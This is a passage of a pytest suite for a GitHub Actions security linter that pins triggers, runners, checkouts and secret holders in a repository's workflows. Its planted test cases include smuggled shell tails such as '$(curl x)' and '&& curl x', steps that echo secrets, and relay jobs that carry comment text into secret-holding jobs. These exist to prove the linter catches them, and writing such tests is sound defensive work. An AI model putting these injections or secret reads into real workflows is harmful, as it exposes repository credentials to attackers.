        ('    - cron: "*/10 * * * *"', '    - cron: "*/10 * * * *"\n    - cron: "0 * * * *"'),
        ("  schedule:\n", "  schedule:\n    # a comment\n"),  # harmless: must stay green
    ],
)
def test_l0_pins_the_comment_workflows_schedule_to_the_one_cron_line(old, new):
    wf = cc_planted(old, new)
    found = trigger_findings(CC, wf)
    if "comment" in new:
        assert found == []
    else:
        assert any("trigger 'schedule' is" in f for f in found), found


def test_l0_red_when_the_comment_workflow_loses_its_schedule():
    wf = cc_planted('  schedule:\n    - cron: "*/10 * * * *"\n', "")
    assert any("are not exactly the" in f for f in trigger_findings(CC, wf))


@pytest.mark.parametrize("trigger", sorted(L0_EXCEPTIONS[CC]))
def test_l0_red_when_the_named_file_gives_one_of_its_triggers_the_wrong_types(trigger):
    good = L0_EXCEPTIONS[CC][trigger]["types"]
    header = f"  {trigger}:\n    types: [{', '.join(good)}]"
    for bad in (f"  {trigger}:", f"  {trigger}:\n    types: [{', '.join(good)}, labeled]", f"  {trigger}:\n    types: [{good[0]}]"):
        wf = cc_planted(header, bad)
        found = trigger_findings(CC, wf)
        assert any(f"trigger {trigger!r} runs on types" in f for f in found), (trigger, bad, found)
    print("RED L0, wrong types:", found[0])


def test_l0_red_when_the_named_file_adds_any_other_trigger():
    wf = cc_planted("on:\n  issue_comment:", "on:\n  workflow_dispatch:\n  issue_comment:")
    assert any("are not exactly the" in f for f in trigger_findings(CC, wf))
    wf = cc_planted("on:\n  issue_comment:", "on:\n  pull_request_target:\n    types: [opened]\n  issue_comment:")
    assert any("are not exactly the" in f for f in trigger_findings(CC, wf))
    wf = cc_planted("  issues:\n    types: [opened, edited]\n", "")
    assert any("are not exactly the" in f for f in trigger_findings(CC, wf))


@pytest.mark.parametrize("event", ["pull_request_review", "pull_request_review_comment"])
def test_a_refless_checkout_under_a_review_event_is_pr_code_because_its_default_is_the_merge_commit(event):
    text = f"name: p\non:\n  {event}:\npermissions: {{}}\njobs:\n  j:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: read\n    steps:\n{BASE_CO}"
    wf = load_text(text)
    assert runs_pr_code(wf, wf["jobs"]["j"])
    ok = text + "        with:\n          ref: ${{ github.event.repository.default_branch }}\n"
    wf = load_text(ok)
    assert not runs_pr_code(wf, wf["jobs"]["j"])
    # and a self-hosted label under it is red by L1, like under pull_request
    wf = load_text(text.replace("runs-on: ubuntu-latest", "runs-on: self-hosted"))
    assert l1_findings("p.yml", wf) == ["L1 p.yml: job 'j' runs-on 'self-hosted' (must be the literal ubuntu-latest)"]
    # the issue events do not default to a merge commit
    for e in ("issue_comment", "issues"):
        wf = load_text(text.replace(event, e))
        assert not runs_pr_code(wf, wf["jobs"]["j"])


def test_l2_d_every_comment_workflow_holder_is_green_and_each_job_holds_one_secret():
    wf = load_text(cc_text())
    assert l2_secret_findings(CC, wf) == [] and l2_findings(CC, wf) == [] and l1_findings(CC, wf) == [] and l3_findings(CC, wf) == []
    assert l4_findings(CC, cc_text(), allow_list=True) == []
    held = {j: [s for s in SECRETS if mentions_secret(job, s)] for j, job in wf["jobs"].items()}
    assert held == {"detect": [OVERLAY_SECRET], "minimise": [MINIMISE_SECRET], "alert": [ALERT_SECRET]}, held


CC_PERSIST = "          persist-credentials: false\n"
CC_DEVIATIONS = [
    # (what, job or None, old, new, expect)
    ("a checkout of the PR head", "minimise", CC_PERSIST, "          ref: ${{ github.event.pull_request.head.sha }}\n" + CC_PERSIST, "checks out with a `ref`"),
    ("a checkout of the merge ref", "alert", CC_PERSIST, "          ref: ${{ github.sha }}\n" + CC_PERSIST, "checks out with a `ref`"),
    ("a checkout of the default branch by ref", "detect", CC_PERSIST, "          ref: main\n" + CC_PERSIST, "checks out with a `ref`"),
    ("a checkout of another repository", "detect", CC_PERSIST, "          repository: someone/else\n" + CC_PERSIST, "checks out with a `ref` or a `repository`"),
    ("persisted credentials", "minimise", "persist-credentials: false", "persist-credentials: true", "persist-credentials: false"),
    ("a self-hosted runner", "alert", "runs-on: ubuntu-latest   # literal, always", "runs-on: ${{ vars.CI_RUNNER }}", "must be the literal"),
    ("another job's environment", "minimise", "environment: comment-minimise", "environment: leak-check", "names the environment 'leak-check'"),
    ("no environment", "alert", "    environment: comment-alert   # the scope of the alert token\n", "", "names no `environment:`"),
    ("a write permission", "minimise", "      contents: read\n    steps:", "      contents: write\n    steps:", "read values only"),
    ("a second step", "minimise", "        run: python3 .github/workflows/scripts/comment_containment.py minimise", "        run: python3 .github/workflows/scripts/comment_containment.py minimise\n      - run: echo done", "exactly two steps"),
    ("another subcommand on the alert job", "alert", "comment_containment.py alert", "comment_containment.py detect", "exactly two steps"),
    ("another script on the detect job", "detect", "comment_containment.py detect", "leak_check.py", "exactly two steps"),
    ("a shell option on the minimise job", "minimise", "comment_containment.py minimise", "comment_containment.py minimise --x $(curl x)", "other than one staged script"),
    ("a third-party action beside the secret", "alert", "      - name: open the alerts", "      - uses: someone/some-action@v1\n      - name: open the alerts", "only actions/checkout"),
    ("the minimise secret in the alert job", "alert", "          OVERLAY_ALERT_TOKEN:", "          COMMENT_MINIMISE_TOKEN: ${{ secrets.COMMENT_MINIMISE_TOKEN }}\n          OVERLAY_ALERT_TOKEN:", "a secret other than its own"),
    ("the alert secret in the detect job", "detect", "          LC_OVERLAY_REPO:", "          OVERLAY_ALERT_TOKEN: ${{ secrets.OVERLAY_ALERT_TOKEN }}\n          LC_OVERLAY_REPO:", "a secret other than its own"),
    ("the secret in the run text", "minimise", "scripts/comment_containment.py minimise", "scripts/comment_containment.py minimise ${{ secrets.COMMENT_MINIMISE_TOKEN }}", "outside its `env:`"),
    ("a job-level env holding a secret", "alert", "    timeout-minutes: 5", "    timeout-minutes: 5\n    env:\n      T: ${{ secrets.OVERLAY_ALERT_TOKEN }}", "job-level `env:`"),
    ("a comment's text in a step env", "detect", "          LC_OVERLAY_REPO:", "          BODY: ${{ github.event.comment.body }}\n          LC_OVERLAY_REPO:", "not on the holder allow-list"),
    ("an issue title in a step env", "alert", "          CC_HITS:", "          T: ${{ github.event.issue.title }}\n          CC_HITS:", "not on the holder allow-list"),
    ("a computed value in a step env", "minimise", "          CC_HITS:", "          T: ${{ format('{0}', github.event.comment.body) }}\n          CC_HITS:", "not on the holder allow-list"),
    ("another secret read in the minimise env", "minimise", "          CC_HITS:", "          T: ${{ secrets.DEPLOY_KEY }}\n          CC_HITS:", "not on the holder allow-list"),
    ("event text in a job output", "detect", "      hit: ${{ steps.scan.outputs.hit }}", "      hit: ${{ github.event.comment.body }}", "not on the holder allow-list"),
]


@pytest.mark.parametrize(("what", "job", "old", "new", "expect"), [d for d in CC_DEVIATIONS if d[2] is not None])
def test_l2_d_red_on_each_planted_deviation_of_a_comment_workflow_holder(what, job, old, new, expect):
    wf = cc_planted(old, new, job=job)
    found = l2_secret_findings(CC, wf) + l2_findings(CC, wf) + l1_findings(CC, wf)
    assert any(expect in f for f in found), (what, found)
    print("RED L2 (d):", what, "->", [f for f in found if expect in f][0])


def test_l2_d_red_when_the_comment_workflow_gets_a_trigger_its_holders_are_not_named_for():
    wf = cc_planted("on:\n  issue_comment:", "on:\n  workflow_dispatch:\n  issue_comment:")
    found = l2_secret_findings(CC, wf)
    assert sum("the workflow has triggers" in f for f in found) == 3, found  # each of the three holders


@pytest.mark.parametrize("secret", [MINIMISE_SECRET, ALERT_SECRET, OVERLAY_SECRET])
@pytest.mark.parametrize(
    "ref",
    [
        "      - run: echo ${{ secrets.<S> }}",
        "      - run: echo ${{ secrets.<l> }}",
        "      - run: echo ${{ secrets['<S>'] }}",
        "      - run: echo ${{ toJSON(secrets) }}",
    ],
)
def test_l2_d_red_on_an_extra_job_reading_any_of_the_secrets_in_the_comment_workflow_or_another(secret, ref):
    extra = "  extra:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: read\n    steps:\n" + ref.replace("<S>", secret).replace("<l>", secret.lower()) + "\n"
    for rel in (CC, CI, LC):
        found = l2_secret_findings(rel, load_text(public_texts()[rel] + extra))
        assert any("job 'extra'" in f for f in found), (rel, ref, found)
    print("RED L2 (d), an extra job:", ref.strip(), "->", found[0])


def test_l2_d_red_on_a_secret_at_workflow_level_in_the_comment_workflow_for_each_secret():
    for s in SECRETS:
        wf = cc_planted("permissions: {}\n", f"permissions: {{}}\nenv:\n  T: ${{{{ secrets.{s} }}}}\n")
        assert any("a workflow-level key references the secret " + s in f for f in l2_secret_findings(CC, wf)), s


def test_l2_d_red_on_a_holder_given_to_the_wrong_workflow_the_minimise_secret_in_the_leak_check_job():
    wf, _ = mutate(HOLD, "          LC_OVERLAY_REPO: 740Dave/factlattice-deploy", "          LC_OVERLAY_REPO: 740Dave/factlattice-deploy\n          X: ${{ secrets.COMMENT_MINIMISE_TOKEN }}")
    found = l2_secret_findings(HOLD, wf)
    assert any("a secret other than its own OVERLAY_READ_TOKEN" in f for f in found), found


def test_the_secret_table_and_the_sdlc_row_agree():
    """The SDLC row names every holder the table lists (a holder added to one and not the other is red)."""
    sdlc = open(os.path.join(ROOT, "SDLC.md"), encoding="utf-8").read() if DEV_REPO else None
    if sdlc is None:
        pytest.skip("SDLC.md is not in the published tree")
    row = next(x for x in sdlc.splitlines() if "[CI-PUBLIC-SECRETS-HAVE-NAMED-HOLDERS]" in x)
    for s in SECRETS:
        assert s in row, s
    for _n, j in HOLDER_SHAPE:
        assert f"`{j}`" in row, j


# ---------------------------------------------------------------------------------------------------------------------------------- the relay probe (a helper job that carries event text into a holder)
RELAY_JOB = "  relay:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: read\n    outputs:\n      b: ${{ github.event.comment.body }}\n    steps:\n      - run: echo hi\n"


def relay_planted(holder, key, reader, extra_job=RELAY_JOB):
    """The comment workflow with a helper job added and `holder`'s `key` env entry reading `reader` instead of the detect job's output."""
    text = cc_text()
    start = text.index(f"\n  {holder}:\n")
    old = f"          {key}: ${{{{ needs.detect.outputs.hits }}}}"
    at = text.index(old, start)
    text = text[:at] + f"          {key}: ${{{{ {reader} }}}}" + text[at + len(old) :]
    return load_text(text + "\n" + extra_job)


@pytest.mark.parametrize("holder", ["minimise", "alert"])
def test_l2_d_red_on_a_relay_job_that_copies_event_text_into_a_holders_environment(holder):
    """The review's probe: a helper job whose `outputs:` copy the comment body, read by a holder's `env:` as `needs.relay.outputs.b`. It is red because `relay` is not a holder job of this workflow."""
    wf = relay_planted(holder, "CC_HITS", "needs.relay.outputs.b")
    found = l2_secret_findings(CC, wf)
    assert any(f"holder {holder!r}" in f and "needs.relay.outputs.b" in f and "allow-list" in f for f in found), found
    print("RED L2 (d), the relay probe:", [f for f in found if "relay" in f][0])


def test_l2_d_red_on_a_relay_job_that_hides_behind_a_script_output_lookalike_and_on_a_holder_whose_outputs_are_not_script_outputs():
    # a non-holder job whose outputs look like step outputs of a step that runs no staged script
    job = "  relay:\n    runs-on: ubuntu-latest\n    permissions:\n      contents: read\n    outputs:\n      b: ${{ steps.s.outputs.b }}\n    steps:\n      - id: s\n        run: echo b=$X >> $GITHUB_OUTPUT\n        env:\n          X: ${{ github.event.comment.body }}\n"
    wf = relay_planted("minimise", "CC_HITS", "needs.relay.outputs.b", job)
    assert any("needs.relay.outputs.b" in f and "allow-list" in f for f in l2_secret_findings(CC, wf))
    # a holder job that exports event text in its own outputs: the holder is named, but its outputs are not script outputs
    wf = cc_planted("      hits: ${{ steps.scan.outputs.hits }}", "      hits: ${{ github.event.comment.body }}")
    assert any("holder 'detect'" in f and "`outputs:`" in f for f in l2_secret_findings(CC, wf))
    wf = cc_planted("      hits: ${{ steps.scan.outputs.hits }}", "      hits: ${{ steps.other.outputs.hits }}")
    assert any("holder 'detect'" in f and "`outputs:`" in f for f in l2_secret_findings(CC, wf))


# ---------------------------------------------------------------------------------------------------------------------------------- the shared leak-check workflow (a reusable workflow, `workflow_call`)
# The plants below are the REAL file (publish/github/workflows/shared-leak-check.yml) with one change each: the lint must ALLOW exactly this name and shape and refuse every other, so each
# plant's old text must be found in the real file (`sh` and `shared_wf` fail on a plant that hangs on nothing). An edit of the real file that moves a plant's anchor is a change to this table.
SHARED_TEXT = public_texts()[SHARED]


def shared_wf(*edits, text=SHARED_TEXT):
    """The planted shared file with each (old, new) edit applied once; an edit whose `old` is not in the text is a broken plant, not a pass."""
    for old, new in edits:
        assert old in text, old
        text = text.replace(old, new, 1)
    return load_text(text)


def test_the_real_shared_file_is_the_shape_this_section_means():
    wf = shared_wf()
    assert events(wf) == {"workflow_call"} and list(wf["jobs"]) == ["leak-check"]
    assert wf["jobs"]["leak-check"]["runs-on"] == LITERAL


# ---- amendment 1: L0 allows `workflow_call` for the shared file only
def test_l0_allows_workflow_call_for_the_shared_file_and_names_its_reason():
    found = trigger_findings(SHARED, shared_wf())
    assert found == [], found
    entry = L0_EXCEPTIONS[SHARED]["workflow_call"]
    assert len(entry["reason"]) > 40 and entry["types"] is None


@pytest.mark.parametrize(
    "other", ["leak-check.yml", "ci.yml", "merge-queue.yml", CC, "other.yml", "shared-leak-check.yaml", "Shared-leak-check.yml", "x-shared-leak-check.yml", "scripts/shared-leak-check.yml"]
)
def test_l0_refuses_workflow_call_in_every_other_file_with_the_reason_it_has_today(other):
    found = trigger_findings(other, shared_wf())
    refusal = f"L0 {other}: trigger 'workflow_call' is not allowed ({REFUSED_TRIGGERS['workflow_call']})"
    assert refusal in found, found
    if other != CC:  # the comment workflow is itself named in the table, so it is also told it is not exactly the triggers it is named for
        assert found == [refusal], found
    print("RED L0, workflow_call under another file name:", refusal)


@pytest.mark.parametrize("rel", [LC, CI, MQ, CC])
def test_l0_refuses_workflow_call_added_to_a_real_public_workflow(rel):
    text = re.sub(r"^on:\n", "on:\n  workflow_call:\n", public_texts()[rel], count=1, flags=re.M)
    found = trigger_findings(rel, load_text(text))
    assert f"L0 {rel}: trigger 'workflow_call' is not allowed ({REFUSED_TRIGGERS['workflow_call']})" in found, found


@pytest.mark.parametrize(
    "edit",
    [
        ("on:\n  workflow_call:\n", "on:\n  pull_request_target:\n    types: [opened]\n  workflow_call:\n"),
        ("on:\n  workflow_call:\n", "on:\n  workflow_dispatch:\n  workflow_call:\n"),
        ("on:\n  workflow_call:\n", "on:\n  push:\n  workflow_call:\n"),
    ],
)
def test_l0_refuses_the_shared_file_with_any_trigger_beside_workflow_call(edit):
    found = trigger_findings(SHARED, shared_wf(edit))
    assert any("are not exactly the ['workflow_call'] this file is named for" in f for f in found), found


# ---- amendment 2: L2 (c) lets the shared file's job check out its own repository at the pinned sha, in exactly one form, and nothing else
OWN_CHECKOUT_FORM = ("repository: ${{ job.workflow_repository }}", "ref: ${{ job.workflow_sha }}")


def test_l2_c_allows_the_shared_files_checkout_in_the_one_form_and_nothing_else_of_it_is_found():
    found = l2_findings(SHARED, shared_wf())
    assert found == [], found


SHARED_CHECKOUT_PLANTS = {
    "ref: the PR head sha": ("ref: ${{ job.workflow_sha }}", "ref: ${{ github.event.pull_request.head.sha }}"),
    "ref: the PR head ref": ("ref: ${{ job.workflow_sha }}", "ref: ${{ github.event.pull_request.head.ref }}"),
    "ref: github.head_ref": ("ref: ${{ job.workflow_sha }}", "ref: ${{ github.head_ref }}"),
    "ref: refs/pull/7/head": ("ref: ${{ job.workflow_sha }}", "ref: refs/pull/7/head"),
    "ref: refs/pull/7/merge": ("ref: ${{ job.workflow_sha }}", "ref: refs/pull/${{ github.event.number }}/merge"),
    "ref: github.sha (the caller's sha)": ("ref: ${{ job.workflow_sha }}", "ref: ${{ github.sha }}"),
    "ref: a branch name": ("ref: ${{ job.workflow_sha }}", "ref: main"),
    "ref: job.workflow_ref (a ref, not the sha)": ("ref: ${{ job.workflow_sha }}", "ref: ${{ job.workflow_ref }}"),
    "ref: the sha form with other spacing": ("ref: ${{ job.workflow_sha }}", "ref: ${{job.workflow_sha}}"),
    "ref: the sha form with text added": ("ref: ${{ job.workflow_sha }}", "ref: ${{ job.workflow_sha }}-x"),
    "ref: the repository form (swapped)": ("ref: ${{ job.workflow_sha }}", "ref: ${{ job.workflow_repository }}"),
    "ref: dropped (the default checkout)": ("          ref: ${{ job.workflow_sha }}\n", ""),
    "repository: github.repository (the caller's)": ("repository: ${{ job.workflow_repository }}", "repository: ${{ github.repository }}"),
    "repository: the PR head repository": (
        "repository: ${{ job.workflow_repository }}",
        "repository: ${{ github.event.pull_request.head.repo.full_name }}",
    ),
    "repository: the literal 740Dave/factlattice": ("repository: ${{ job.workflow_repository }}", "repository: 740Dave/factlattice"),
    "repository: another repository": ("repository: ${{ job.workflow_repository }}", "repository: someone/else"),
    "repository: the sha form (swapped)": ("repository: ${{ job.workflow_repository }}", "repository: ${{ job.workflow_sha }}"),
    "repository: the form with other spacing": ("repository: ${{ job.workflow_repository }}", "repository: ${{job.workflow_repository}}"),
    "repository: dropped (the caller's repository by default)": ("          repository: ${{ job.workflow_repository }}\n", ""),
    "both dropped": ("          repository: ${{ job.workflow_repository }}\n          ref: ${{ job.workflow_sha }}\n", ""),
}


@pytest.mark.parametrize("what", sorted(SHARED_CHECKOUT_PLANTS))
def test_l2_c_is_red_on_a_shared_file_checkout_in_any_form_but_the_one(what):
    wf = shared_wf(SHARED_CHECKOUT_PLANTS[what])
    found = l2_findings(SHARED, wf)
    assert any(f.startswith(f"L2 {SHARED}: job 'leak-check' holds a secret") and "checks out" in f for f in found), found
    print("RED L2 (c), shared file:", what, "->", found[0][:120])


def test_l2_c_is_red_on_a_second_checkout_step_in_the_shared_file_with_a_pr_ref():
    extra = (
        "      - uses: actions/checkout@11d5960a326750d5838078e36cf38b85af677262 # v4.4.0\n        with:\n          ref: ${{ github.event.pull_request.head.sha }}\n"
        "          path: pr\n"
    )
    wf = shared_wf(("      - name: check the pull request's title", extra + "      - name: check the pull request's title"))
    found = l2_findings(SHARED, wf)
    assert any("holds a secret" in f and "checks out" in f for f in found), found


@pytest.mark.parametrize("other", ["leak-check.yml", "other.yml", CC, "ci.yml", "merge-queue.yml", "shared-leak-check.yaml"])
def test_l2_c_stays_refused_for_a_secret_holding_job_in_another_file_that_names_the_shared_forms(other):
    """The same job, same job id, in any other file: it holds a secret and names a `repository` and a `ref`, so the old rule refuses it, both keys."""
    found = l2_findings(other, shared_wf())
    assert any("checks out another `repository`" in f for f in found), found
    assert any("checks out `ref: ${{ job.workflow_sha }}`" in f for f in found), found
    print("RED L2 (c), the shared job under another file name:", other)


def test_l2_c_stays_refused_for_another_job_id_in_the_shared_file():
    wf = shared_wf(("  leak-check:\n    name: leak-check", "  scan:\n    name: scan"))
    found = l2_findings(SHARED, wf)
    assert any("job 'scan' holds a secret" in f and "another `repository`" in f for f in found), found


@pytest.mark.parametrize("repository", ["someone/else", "740Dave/factlattice", "${{ github.repository }}", "${{ job.workflow_repository }}"])
def test_l2_c_stays_refused_for_a_planted_secret_holding_job_that_names_a_repository(repository):
    steps = BASE_CO + f"        with:\n          repository: {repository}\n" + SECRET_ENV
    found = l2_findings("planted.yml", load_text(plant("  push:", READ, steps)))
    assert any("checks out another `repository`" in f for f in found), found


# ---- amendment 4: every job of the shared file runs on the literal `ubuntu-latest` (L1 sees `workflow_call` files)
NOT_THE_LITERAL = [
    "self-hosted",
    "[self-hosted, linux]",
    "${{ vars.CI_RUNNER }}",
    "ubuntu-22.04",
    "ubuntu-24.04",
    "${{ 'ubuntu-latest' }}",
    "macos-latest",
    "Ubuntu-Latest",
    "{group: big-runners}",
    "[ubuntu-latest]",
]
SECOND_JOB = "  second:\n    runs-on: %s\n    permissions:\n      contents: read\n    steps:\n      - run: echo hi\n"


def test_l1_is_green_on_the_shared_file_with_the_literal_runner_in_every_job():
    assert l1_findings(SHARED, shared_wf()) == []
    wf = load_text(SHARED_TEXT + "\n" + SECOND_JOB % "ubuntu-latest")
    assert l1_findings(SHARED, wf) == []


@pytest.mark.parametrize("runner", NOT_THE_LITERAL)
def test_l1_is_red_on_a_shared_file_holder_job_on_any_runner_but_the_literal(runner):
    found = l1_findings(SHARED, shared_wf(("runs-on: ubuntu-latest", f"runs-on: {runner}")))
    assert len(found) == 1 and found[0].startswith(f"L1 {SHARED}: job 'leak-check' runs-on "), found
    print("RED L1, shared file:", found[0])


@pytest.mark.parametrize("runner", NOT_THE_LITERAL)
def test_l1_is_red_on_a_second_job_of_the_shared_file_on_any_runner_but_the_literal(runner):
    wf = load_text(SHARED_TEXT + "\n" + SECOND_JOB % runner)
    found = l1_findings(SHARED, wf)
    assert len(found) == 1 and found[0].startswith(f"L1 {SHARED}: job 'second' runs-on "), found


def test_l1_is_red_on_a_shared_file_job_with_no_runs_on():
    wf = load_text(SHARED_TEXT + "\n  caller:\n    uses: 740Dave/factlattice/.github/workflows/other.yml@" + "0" * 40 + "\n")
    found = l1_findings(SHARED, wf)
    assert found and found[0].startswith(f"L1 {SHARED}: job 'caller' runs-on None"), found


def test_l1_still_leaves_a_workflow_with_none_of_its_events_alone():
    wf = load_text("name: p\non: push\njobs:\n  j:\n    runs-on: ubuntu-22.04\n    steps:\n      - run: echo hi\n")
    assert l1_findings("planted.yml", wf) == []


# ---- amendment 3: the shared file's entry in L2_SECRET_EXCEPTIONS and HOLDER_SHAPE pins its whole shape (L2 (d))
def shared_secret_findings(wf):
    return l2_secret_findings(SHARED, wf)


def test_the_shared_file_has_its_holder_entry_with_a_reason_and_its_whole_shape():
    assert SHARED_HOLDER in L2_SECRET_EXCEPTIONS and SHARED_HOLDER in HOLDER_SHAPE
    assert isinstance(L2_SECRET_EXCEPTIONS[SHARED_HOLDER], str) and len(L2_SECRET_EXCEPTIONS[SHARED_HOLDER]) > 40
    spec = HOLDER_SHAPE[SHARED_HOLDER]
    assert spec["secret"] == OVERLAY_SECRET and spec["triggers"] == frozenset({"workflow_call"}) and spec["environment"] == "leak-check"
    assert (spec["script"], spec["subcommand"], spec["ref"]) == ("leak_check.py", None, None)
    assert tuple(spec["inputs"]) == ("allowed_terms",) and tuple(spec["declared_secrets"]) == (OVERLAY_SECRET,)
    assert set(L2_OWN_CHECKOUT) <= set(HOLDER_SHAPE), "the own-checkout exception is for a named holder only"
    assert set(L2_OWN_CHECKOUT) == {SHARED_HOLDER}


def test_the_real_shared_file_passes_every_lint():
    wf = shared_wf()
    for lint in (trigger_findings, l1_findings, l2_findings, l2_secret_findings, l3_findings):
        assert lint(SHARED, wf) == [], lint.__name__
    assert l4_findings(SHARED, SHARED_TEXT, allow_list=True) == []


SHARED_SHAPE_PLANTS = {
    # trigger
    "trigger: pull_request_target beside workflow_call": (
        "on:\n  workflow_call:\n",
        "on:\n  pull_request_target:\n    types: [opened]\n  workflow_call:\n",
        "triggers",
    ),
    "trigger: workflow_dispatch beside workflow_call": ("on:\n  workflow_call:\n", "on:\n  workflow_dispatch:\n  workflow_call:\n", "triggers"),
    "trigger: pull_request_target instead of workflow_call": (
        "on:\n  workflow_call:\n    inputs:\n      allowed_terms:\n        description: exact public words whose own findings are suppressed after matching\n        type: string\n        required: false\n        default: \"[]\"\n    outputs:\n      pr_text_sha256:\n        description: the sha256 of the pull request's title and body as this run scanned them (empty when the run was refused or red)\n        value: ${{ jobs.leak-check.outputs.pr_text_sha256 }}\n    secrets:\n      OVERLAY_READ_TOKEN:\n        required: true\n",
        "on:\n  pull_request_target:\n    types: [opened]\n",
        "triggers",
    ),
    # runner
    "runner: self-hosted": ("runs-on: ubuntu-latest", "runs-on: self-hosted", "runs-on"),
    "runner: a vars expression": ("runs-on: ubuntu-latest", "runs-on: ${{ vars.CI_RUNNER }}", "runs-on"),
    "runner: ubuntu-22.04": ("runs-on: ubuntu-latest", "runs-on: ubuntu-22.04", "runs-on"),
    "runner: an expression that evaluates to the literal": ("runs-on: ubuntu-latest", "runs-on: ${{ 'ubuntu-latest' }}", "runs-on"),
    # environment
    "environment: dropped": ("    environment: leak-check\n", "", "environment"),
    "environment: another name": ("environment: leak-check", "environment: other-env", "environment"),
    # steps
    "steps: a step added after": (
        "        run: python3 .github/workflows/scripts/leak_check.py --max-terms-age-hours 192\n",
        "        run: python3 .github/workflows/scripts/leak_check.py --max-terms-age-hours 192\n      - run: echo hi\n",
        "exactly two steps",
    ),
    "steps: a step added before": (
        "    steps:\n",
        "    steps:\n      - run: echo hi\n",
        "exactly two steps",
    ),
    "steps: a package install beside the secret": (
        "    steps:\n",
        "    steps:\n      - uses: actions/setup-python@0b93645e9fea7318ecaed2b359559ac225c90a2b # v5.3.0\n",
        "only actions/checkout may run beside the secret",
    ),
    "steps: the script is another script": ("scripts/leak_check.py", "scripts/other.py", "exactly two steps"),
    "steps: the script has a subcommand": ("leak_check.py --max", "leak_check.py scan --max", "exactly two steps"),
    "steps: a shell tail after the script": ("--max-terms-age-hours 192", "--max-terms-age-hours 192 && curl x", "exactly two steps"),
    "steps: persist-credentials left on": ("persist-credentials: false", "persist-credentials: true", "persist-credentials"),
    # secrets
    "secret: a second secret in the step env": (
        "          LC_OVERLAY_REPO:",
        "          OTHER_TOKEN: ${{ secrets.DEPLOY_KEY }}\n          LC_OVERLAY_REPO:",
        "allow-list",
    ),
    "secret: another named secret of the set in the step env": (
        "          LC_OVERLAY_REPO:",
        "          COMMENT_MINIMISE_TOKEN: ${{ secrets.COMMENT_MINIMISE_TOKEN }}\n          LC_OVERLAY_REPO:",
        "names a secret other than its own",
    ),
    "secret: a second declared secret": (
        "      OVERLAY_READ_TOKEN:\n        required: true\n",
        "      OVERLAY_READ_TOKEN:\n        required: true\n      OTHER_TOKEN:\n        required: false\n",
        "declares",
    ),
    "secret: the declared secret is not required": ("OVERLAY_READ_TOKEN:\n        required: true", "OVERLAY_READ_TOKEN:\n        required: false", "declares"),
    "secret: no secret declared": ("    secrets:\n      OVERLAY_READ_TOKEN:\n        required: true\n", "", "declares"),
    "secret: named in a workflow-level key": ("permissions: {}\n", "permissions: {}\nenv:\n  T: ${{ secrets.OVERLAY_READ_TOKEN }}\n", "workflow-level key"),
    "secret: named in an input's default under on.workflow_call": ("default: \"[]\"", "default: \"${{ secrets.OVERLAY_READ_TOKEN }}\"", "workflow-level key"),
    "secret: named in the run": ("--max-terms-age-hours 192", "--max-terms-age-hours 192 --token ${{ secrets.OVERLAY_READ_TOKEN }}", "names the secret outside its `env:`"),
    # inputs (REQ-ALL-SETS-LOADED / REQ-BUILD-MUTATION-TABLE plant 2)
    "inputs: an optional term_sets that defaults to all, beside allowed_terms": (
        "    secrets:\n",
        "      term_sets:\n        description: which sets to load\n        type: string\n        required: false\n        default: all\n    secrets:\n",
        "declares",
    ),
    "inputs: a term_sets and no allowed_terms": ("      allowed_terms:", "      term_sets:", "declares"),
    "inputs: a second input of any other name": (
        "    secrets:\n",
        "      sets:\n        type: string\n        default: all\n    secrets:\n",
        "declares",
    ),
    "inputs: allowed_terms dropped": (
        "      allowed_terms:\n        description: exact public words whose own findings are suppressed after matching\n        type: string\n        required: false\n        default: \"[]\"\n",
        "",
        "declares",
    ),
    "inputs: none declared": (
        "    inputs:\n      allowed_terms:\n        description: exact public words whose own findings are suppressed after matching\n        type: string\n        required: false\n        default: \"[]\"\n",
        "",
        "declares",
    ),
    "inputs: the step env reads a declared-nowhere input": ("inputs.allowed_terms", "inputs.term_sets", "allow-list"),
    "inputs: the step env reads event text": ("ALLOWED_TERMS: ${{ inputs.allowed_terms }}", "ALLOWED_TERMS: ${{ github.event.pull_request.title }}", "allow-list"),
    "inputs: the step env reads the input inside a longer expression": ("${{ inputs.allowed_terms }}", "${{ inputs.allowed_terms || github.event.pull_request.body }}", "allow-list"),
}


@pytest.mark.parametrize("what", sorted(SHARED_SHAPE_PLANTS))
def test_l2_d_is_red_on_each_one_change_to_the_shared_file(what):
    old, new, rule = SHARED_SHAPE_PLANTS[what]
    found = shared_secret_findings(shared_wf((old, new)))
    assert any(f.startswith(f"L2 {SHARED}:") and rule in f for f in found), found
    print("RED L2 (d), shared file:", what, "->", [f for f in found if rule in f][0][:140])


@pytest.mark.parametrize("what", sorted(SHARED_CHECKOUT_PLANTS))
def test_l2_d_is_red_on_the_shared_files_checkout_in_any_form_but_the_one(what):
    found = shared_secret_findings(shared_wf(SHARED_CHECKOUT_PLANTS[what]))
    assert any(f.startswith(f"L2 {SHARED}: holder 'leak-check' checks out") for f in found), found


def test_l2_d_refuses_the_shared_file_text_under_the_leak_check_workflows_name():
    """That name has its own holder entry (a `pull_request_target` workflow), so the shared text is judged against it. Under the calling file's name it is judged as a caller and refused as one."""
    found = l2_secret_findings(HOLD, shared_wf())
    assert any("holder 'leak-check': the workflow has triggers ['workflow_call']" in f for f in found), found
    found = l2_secret_findings(LC, shared_wf())
    assert any("[trigger]" in f for f in found) and any("[steps]" in f for f in found) and any("[environment]" in f for f in found), found


@pytest.mark.parametrize("other", ["other.yml", CC, "ci.yml", "shared-leak-check.yaml"])
def test_l2_d_refuses_the_shared_file_text_under_any_other_file_name(other):
    found = l2_secret_findings(other, shared_wf())
    assert any(f"job 'leak-check' references the secret {OVERLAY_SECRET} and is not its named holder" in f for f in found), found
    assert any("a workflow-level key references the secret" in f for f in found), found


def test_l2_d_does_not_let_another_holder_read_an_input_or_declare_a_secret():
    """The input form and the declaration are the shared entry's own: the existing holders get no `inputs.` expression and no `workflow_call` declaration from it."""
    text = lint_texts()[HOLD].replace("          LC_OVERLAY_REPO:", "          ALLOWED_TERMS: ${{ inputs.allowed_terms }}\n          LC_OVERLAY_REPO:", 1)
    assert "inputs.allowed_terms" in text
    assert any("allow-list" in f for f in l2_secret_findings(HOLD, load_text(text)))
    text = re.sub(r"^on:\n", "on:\n  workflow_call:\n    secrets:\n      OVERLAY_READ_TOKEN:\n        required: true\n", lint_texts()[HOLD], count=1, flags=re.M)
    found = l2_secret_findings(HOLD, load_text(text)) + trigger_findings(HOLD, load_text(text))
